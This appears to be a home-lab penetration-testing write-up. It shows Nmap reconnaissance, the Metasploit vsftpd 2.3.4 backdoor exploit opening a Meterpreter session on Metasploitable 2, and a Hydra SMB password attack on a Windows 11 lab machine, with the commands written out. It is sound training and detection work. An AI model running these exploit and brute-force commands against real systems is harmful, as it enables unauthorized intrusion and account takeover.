# Phase 4: Attack Simulation and Penetration Testing

**Objective:** Simulate offensive security activities including reconnaissance, vulnerability identification, exploitation, and credential attacks.

---

## Tools Used

- Kali Linux (192.168.56.20)
- Nmap
- Hydra
- Metasploit Framework
- Metasploitable 2 (192.168.56.104)

---

## Step 1: Network Reconnaissance

**Command:**
```bash
nmap -sV -O 192.168.56.0/24
```

**Outcome:** Discovered active systems, open ports, and operating system fingerprints across the lab subnet.

---

## Step 2: Vulnerability Scanning

**Command:**
```bash
nmap -A 192.168.56.104
```

![Nmap scan of Metasploitable 2](assets/nmap-Metasploit.png)

*Figure 1. Nmap identifying vsftpd 2.3.4 on port 21, May 28, 2026.*

**Findings:** Multiple intentionally vulnerable services were identified on Metasploitable 2, including an exposed FTP service running vsftpd 2.3.4.

---

## Step 3: Exploitation Using Metasploit

**Commands:**
```bash
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.104
set LHOST 192.168.56.20
run
```

![Metasploit session on Metasploitable 2](assets/Metasploit-Kali.png)

*Figure 2. The vsftpd backdoor exploit opening a Meterpreter session, May 28, 2026.*

**Outcome:** Successfully exploited the vulnerable FTP backdoor on Metasploitable 2 and opened a Meterpreter session.

---

## Step 4: Credential Attack Simulation

**Command:**
```bash
hydra -l Administrator -P passwords.txt smb://192.168.56.30
```

**Outcome:** Launched a password attack against the Windows 11 workstation over SMB (port 445). Failed logons of this type are recorded in Windows as Event ID 4625, the event monitored in Phase 5.

![Hydra run against Windows 11](assets/Attacking-Windows11.png)

*Figure 3. Hydra starting against the Windows 11 workstation, May 28, 2026. This run used a one-entry password list, so it shows one login attempt. A longer list and a dedicated test account are needed to test the lockout policy.*

---

## Risks Identified

| Risk | Severity |
|---|---|
| Outdated / unpatched services | High |
| Vulnerable FTP service (vsftpd backdoor) | Critical |
| Weak authentication exposure | High |
| Poor service hardening | Medium |

---

## Skills Demonstrated

- Penetration Testing
- Vulnerability Identification
- Network Enumeration
- Exploitation Techniques
- Credential Attack Simulation

---

## Lessons Learned

This phase demonstrated how attackers identify and exploit weaknesses in poorly secured systems using publicly available tools.

It also reinforced the importance of logging and monitoring suspicious authentication activity — failed logons (Event ID 4625) are the link between this attack and the Splunk monitoring in Phase 5.
